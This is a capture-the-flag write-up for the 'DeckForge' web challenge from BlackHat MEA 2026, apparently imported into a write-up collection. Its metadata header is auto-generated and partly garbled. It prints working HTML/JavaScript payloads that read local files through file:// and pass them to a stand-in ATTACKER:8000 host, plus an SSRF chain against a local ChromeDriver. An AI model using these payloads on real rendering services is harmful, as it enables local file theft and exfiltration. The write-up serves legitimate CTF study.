---
title: "DeckForge -- BlackHat MEA 2026"
contest: "Unknown CTF"
year: "2026"
difficulty: "medium"
vuln_type: "web_ssrf"
attack_chain: "sudo apt install -y curl python3 && pip3 install requests → html"
key_payload: "curl python3 && pip3 install requests"
one_liner: "DeckForge -- BlackHat MEA 2026"
lesson: "|"
quality: "medium"
full_path: "Unknown CTF-DeckForge -- BlackHat MEA 2026.full.md"
meta_path: "Unknown CTF-DeckForge -- BlackHat MEA 2026.meta.md"
images_removed: true
images_removed_count: 3
schema_version: "v3.1.0-GitHub-Import"
summary: "DeckForge -- BlackHat MEA 2026"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 5
images_count: 3
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/secopssite/BHMEA26/blob/main/web/deckforge.md"
wp_author: "secopssite/ShadyHackers"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（BHMEA26）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: BHMEA26"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# DeckForge -- BlackHat MEA 2026

<div align="center">

# DeckForge -- BlackHat MEA 2026

![Difficulty](https://img.shields.io/badge/Difficulty-Medium-orange?style=for-the-badge)
![Category](https://img.shields.io/badge/Category-Web-blue?style=for-the-badge)
![Status](https://img.shields.io/badge/Status-Solved-brightgreen?style=for-the-badge)

</div>

> Educational, authorized CTF environment (BlackHat MEA Qualification CTF 2026).

## Challenge Information

| Field | Value |
|-------|-------|
| Name | DeckForge |
| Category | Web (SSRF / headless browser / local file read) |
| Difficulty | Medium |
| Solves | ~215 |
| Prompt | *"...renderer runs a real browser with local resources enabled... Recover the flag from the worker without uploading it."* |
| Flag | per-instance — captured: `BHFlagY{3bc751ec84776f152297cbc6c5e8d53a}` (another run: `BHFlagY{879b9b8fccd447a6a1ac233f4971bd1e}`) |

## Overview

DeckForge renders attacker HTML into preview images with a **real browser** (local
resources enabled) and a **nearby ChromeDriver helper**. Make the render read a
runner-local flag file and smuggle it out through the preview pipeline — never uploading
it.

## Enumeration

```bash
sudo apt install -y curl python3 && pip3 install requests
python3 -m http.server 8000                      # a sink (referenced as ATTACKER:8000)
curl -s -X POST http://HOST/render -d 'html=<h1>test</h1>' | head
```

## Solution

### 1. Read a local file in the render

```html
<iframe src="file:///runner/flag.txt"></iframe>
<img src="file:///runner/flag_*.txt">
<script>fetch('file:///runner/flag.txt').then(r=>r.text()).then(t=>location='http://ATTACKER:8000/?'+t)</script>
```

### 2. SSRF to the ChromeDriver helper (runner-owned session)

```html
<script>
fetch('http://127.0.0.1:9515/session', {method:'POST',
      body:'{"capabilities":{"alwaysMatch":{"browserName":"chrome"}}}'})
 .then(r=>r.json()).then(s=>{
   const id=s.value.sessionId;
   return fetch(`http://127.0.0.1:9515/session/${id}/url`,{method:'POST',
          body:JSON.stringify({url:'file:///runner/flag.txt'})})
     .then(()=>fetch(`http://127.0.0.1:9515/session/${id}/source`)).then(r=>r.json());
 })
 .then(src=>{ new Image().src='http://ATTACKER:8000/?d='+encodeURIComponent(src.value); });
</script>
```

### 3. Collect the flag

```bash
# your listener receives:  /?d=...BHFlagY%7B3bc751...%7D...
```

`exploit.py` in the folder automates the SSRF-to-ChromeDriver read.
> Gotcha: respawning the helper with `--remote-debugging-pipe` **without**
> `--disable-crashpad` segfaults it — respawn the container clean instead.

## Official detail (from the author writeup)

```text
Entry point   : /html-to-image
Capabilities  : JavaScript + file:// enabled in the renderer
Internal svc  : ChromeDriver, candidate ports 38560..38567
Chrome option : --allowed-origins=*   (lets your page create a WebDriver session)
Exfil         : JPEG grayscale brightness bars (encode flag bytes as pixel brightness)
```

Your rendered page **scans the internal ports 38560-38567**, creates a WebDriver session
(the driver runs `--allowed-origins=*`), and thereby gains the higher-privileged **runner**
context. It locates the flag filename in a local directory and returns the content encoded
as **grayscale brightness bars** in the preview JPEG (decode the bars → bytes).

## Flag

Per-instance. Captured: `BHFlagY{3bc751ec84776f152297cbc6c5e8d53a}`; another run:
`BHFlagY{879b9b8fccd447a6a1ac233f4971bd1e}`.

## Notes / gotchas

- "HTML → headless preview with `file://`" ⇒ SSRF to the local **ChromeDriver**
  (scan ports 38560-38567; `--allowed-origins=*` lets your page open a session) → a
  **runner-owned** browser reads local files; exfil the bytes as JPEG brightness bars.

## References

- Official author writeup + solver:
  [stack1245/BlackHat-MEA-Qualification-CTF-2026](https://github.com/stack1245/BlackHat-MEA-Qualification-CTF-2026)
  → `web/DeckForge/` (`solve.py`, `writeup/en.md`, `analysis/original-write-up.md`).

## Tooling

curl, Python (JPEG brightness-bar decode), ChromeDriver WebDriver HTTP API.
